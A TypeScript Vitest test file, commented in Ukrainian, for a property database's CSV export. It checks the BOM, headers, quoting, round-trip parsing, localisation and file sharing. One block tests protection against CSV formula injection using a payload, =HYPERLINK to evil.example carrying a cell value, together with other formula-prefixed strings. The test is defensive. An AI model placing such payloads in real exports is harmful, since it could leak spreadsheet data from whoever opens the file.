import { describe, it, expect, afterEach, vi } from 'vitest'
import { buildCsvText, tableColumns } from '@/lib/export/table'
import { generateCsv } from '@/lib/export/csvExport'
import { parseCsv, CSV_BOM } from '@/lib/csv'
import { loadLang } from '@/lib/i18n'
import { makeDb, makeProp, makeProps, makePhoto } from './helpers/exportFixtures'

/**
 * CSV — це файл, який власник потім ЗАВАНТАЖУЄ НАЗАД через імпорт і який
 * надсилає третім особам. Тому тут перевіряється не «що там написано», а три
 * речі, на яких це тримається: структура (імпорт читає перший рядок як
 * заголовки), цілісність значень (кома, лапка, перенос у полі не ріжуть рядок)
 * і безпека (вільний текст редактора команди не стає формулою в Excel).
 */

afterEach(async () => { await loadLang('uk') })

const CUR = '$'
const parse = (text: string) => parseCsv(text)

describe('CSV: структура', () => {
  it('починається з BOM — без нього Excel читає кирилицю як кракозябри', () => {
    expect(buildCsvText(makeDb(), makeProps(), false, CUR).startsWith(CSV_BOM)).toBe(true)
  })

  it('перший рядок — заголовки, без титульного блоку XLSX', () => {
    const rows = parse(buildCsvText(makeDb(), makeProps(), false, CUR))
    // Імпорт бере ПЕРШИЙ рядок за заголовки: «База: …» зверху зробила б власний
    // експорт незавантажуваним.
    expect(rows[0]).toEqual(tableColumns(CUR).map((c) => c.header))
    expect(rows[0][0]).toBe('№')
  })

  it('кожен рядок має стільки полів, скільки заголовків', () => {
    const rows = parse(buildCsvText(makeDb(), makeProps(), false, CUR))
    expect(rows.length).toBe(1 + makeProps().length)
    for (const r of rows) expect(r).toHaveLength(rows[0].length)
  })

  it('підсумкового рядка немає — SUM у плоскому тексті імпорт прочитав би як обʼєкт', () => {
    const text = buildCsvText(makeDb(), makeProps(), false, CUR)
    expect(text).not.toContain('SUM(')
    expect(text).not.toContain('РАЗОМ')
  })

  it('роздільник рядків — CRLF, як чекають Excel і наш парсер', () => {
    const text = buildCsvText(makeDb(), makeProps(), false, CUR)
    expect(text.split('\r\n')).toHaveLength(1 + makeProps().length)
  })

  it('«лише вільні» скорочує рядки даних, заголовки лишаються', () => {
    const rows = parse(buildCsvText(makeDb(), makeProps(), true, CUR))
    expect(rows).toHaveLength(2)
    expect(rows[1][1]).toBe('Приміщення 2')
  })

  it('порожня база — один рядок заголовків і нічого більше', () => {
    expect(parse(buildCsvText(makeDb(), [], false, CUR))).toHaveLength(1)
  })
})

describe('CSV: цілісність значень', () => {
  const tricky = makeProp(1, {
    name: 'Офіс, "Північний"',
    tenant_name: 'ТОВ «Ромашка»; ФОП Кравець',
    description: 'перший рядок\nдругий рядок',
    address: 'вул. Хрещатик, 1',
  })

  it('кома, лапка, крапка з комою й перенос у полі переживають круговий рейс', () => {
    const rows = parse(buildCsvText(makeDb(), [tricky], false, CUR))
    const idx = (id: string) => tableColumns(CUR).findIndex((c) => c.id === id)
    expect(rows[1][idx('name')]).toBe(tricky.name)
    expect(rows[1][idx('tenant')]).toBe(tricky.tenant_name)
    expect(rows[1][idx('description')]).toBe(tricky.description)
    expect(rows[1][idx('address')]).toBe(tricky.address)
  })

  it('числа лишаються числами: десяткова ставка не стає текстом із комою', () => {
    const p = makeProp(1, { rent_rate: 12.5, area_total: 40.25, area_useful: 38 })
    const rows = parse(buildCsvText(makeDb(), [p], false, CUR))
    const idx = (id: string) => tableColumns(CUR).findIndex((c) => c.id === id)
    expect(rows[1][idx('rentRate')]).toBe('12.5')
    expect(rows[1][idx('areaTotal')]).toBe('40.25')
  })

  it('посилання на фото — одним полем через пробіл, у порядку sort_order', () => {
    const p = makeProp(1, { photos: [makePhoto(1, 5, 2), makePhoto(1, 4, 1)] })
    const rows = parse(buildCsvText(makeDb(), [p], false, CUR))
    const cell = rows[1][tableColumns(CUR).findIndex((c) => c.id === 'photos')]
    const urls = cell.split(' ')
    expect(urls).toHaveLength(2)
    expect(urls[0]).toMatch(/\/4\.jpg$/)
    expect(urls[1]).toMatch(/\/5\.jpg$/)
  })
})

/**
 * Поля РЯДКА ЯК ЗАПИСАНО У ФАЙЛ — без розекранування. `parseCsv` знімає
 * апостроф-префікс на читанні (так круговий рейс лишається тотожним), тож
 * перевіряти захист через нього неможливо: він показав би вже розекранований
 * текст, і гард проходив би на файлі без жодного захисту.
 */
function rawFields(line: string): string[] {
  const out: string[] = []
  let cur = ''
  let inQ = false
  for (let i = 0; i < line.length; i++) {
    const ch = line[i]
    if (inQ) {
      if (ch === '"' && line[i + 1] === '"') { cur += '"'; i++ }
      else if (ch === '"') inQ = false
      else cur += ch
    } else if (ch === '"') inQ = true
    else if (ch === ',') { out.push(cur); cur = '' }
    else cur += ch
  }
  out.push(cur)
  return out
}

/** Рядок даних №1 (після заголовків) сирими полями. Перенос усередині поля
 *  ріже `split`, тож фікстури цього блоку без переносів. */
const rawRow = (text: string) => rawFields(text.split('\r\n')[1])

describe('CSV: формульна інʼєкція', () => {
  /**
   * Вільний текст обʼєкта може писати РЕДАКТОР КОМАНДИ у чужу базу, а власник
   * надсилає вивантажений файл далі. Лапки не захист — Excel вирішує «це
   * формула» ПІСЛЯ зрізання лапок; рятує лише префікс `'`.
   */
  const evil = '=HYPERLINK("http://evil.example/?x="&A1,"клік")'
  const idx = (id: string) => tableColumns(CUR).findIndex((c) => c.id === id)

  it('поле, що починається з = + - @, у файлі має префікс апострофа', () => {
    const p = makeProp(1, { name: evil, tenant_name: '+380501112233', address: '-1+1', description: '@SUM(A1)' })
    const raw = rawRow(buildCsvText(makeDb(), [p], false, CUR))
    expect(raw[idx('name')]).toBe(`'${evil}`)
    expect(raw[idx('tenant')]).toBe("'+380501112233")
    expect(raw[idx('address')]).toBe("'-1+1")
    expect(raw[idx('description')]).toBe("'@SUM(A1)")
  })

  it('жодне ТЕКСТОВЕ поле файлу не починається з формульного символу', () => {
    const p = makeProp(1, { name: '=1+1', floor: '+5', tenant_name: '@x', landlord_name: '-y', address: '\t=z', description: '=q' })
    const raw = rawRow(buildCsvText(makeDb(), [p], false, CUR))
    // Антивакуум: поля справді заповнені, а не порожні (порожнє б «пройшло» завжди).
    expect(raw[idx('name')]).toBe("'=1+1")
    for (const cell of raw) expect(cell, cell).not.toMatch(/^[=+\-@\t\r]/)
  })

  it('парсер знімає префікс назад: круговий рейс тотожний', () => {
    const p = makeProp(1, { name: '=1+1', tenant_name: '@x' })
    const rows = parse(buildCsvText(makeDb(), [p], false, CUR))
    expect(rows[1][idx('name')]).toBe('=1+1')
    expect(rows[1][idx('tenant')]).toBe('@x')
    // …і звичайний текст, що ПОЧИНАЄТЬСЯ з апострофа, не втрачає його.
    const q = makeProp(1, { name: "'Північний'" })
    expect(parse(buildCsvText(makeDb(), [q], false, CUR))[1][idx('name')]).toBe("'Північний'")
  })

  it('відʼємне ЧИСЛО лишається числом: префікс зробив би з нього текст, який Excel не підсумує', () => {
    const p = makeProp(1, { rent_type: 'fixed', rent_rate: -5 })
    const raw = rawRow(buildCsvText(makeDb(), [p], false, CUR))
    expect(raw[idx('rentRate')]).toBe('-5')
  })
})

describe('CSV: англійською', () => {
  it('заголовки англійські, дати ISO, службових значень немає', async () => {
    await loadLang('en')
    const p = makeProp(1, { status: 'occupied', lease_start_date: '2025-01-05', area_basis: 'useful', area_useful: 10, rent_rate: 5 })
    const rows = parse(buildCsvText(makeDb(), [p], false, CUR))
    const idx = (id: string) => tableColumns(CUR).findIndex((c) => c.id === id)
    expect(rows[0][idx('name')]).toBe('Name')
    expect(rows[1][idx('status')]).toBe('Occupied')
    expect(rows[1][idx('leaseFrom')]).toBe('2025-01-05')
    expect(rows[1][idx('areaBasis')]).toBe('usable')
    expect(rows[1].join('|')).not.toMatch(/occupied|for_sale|per_m2/)
  })
})

describe('generateCsv: віддача файлу', () => {
  it('віддає Blob text/csv з ім’ям бази, а текст дорівнює buildCsvText', async () => {
    let captured: { file?: File } = {}
    Object.defineProperty(navigator, 'canShare', { configurable: true, value: () => true })
    Object.defineProperty(navigator, 'share', {
      configurable: true,
      value: vi.fn(async (data: { files: File[] }) => { captured = { file: data.files[0] } }),
    })
    try {
      await generateCsv(makeDb({ name: 'БЦ Рубін' }), makeProps(), false, CUR)
      expect(captured.file).toBeDefined()
      expect(captured.file!.type).toMatch(/^text\/csv/)
      expect(captured.file!.name).toMatch(/\.csv$/)
      const text = await new Promise<string>((res) => {
        const fr = new FileReader()
        fr.onload = () => res(String(fr.result))
        fr.readAsText(captured.file!)
      })
      // FileReader.readAsText зрізає BOM — порівнюємо вміст без нього.
      expect(text.replace(CSV_BOM, '')).toBe(buildCsvText(makeDb({ name: 'БЦ Рубін' }), makeProps(), false, CUR).replace(CSV_BOM, ''))
    } finally {
      Reflect.deleteProperty(navigator, 'share')
      Reflect.deleteProperty(navigator, 'canShare')
    }
  })
})
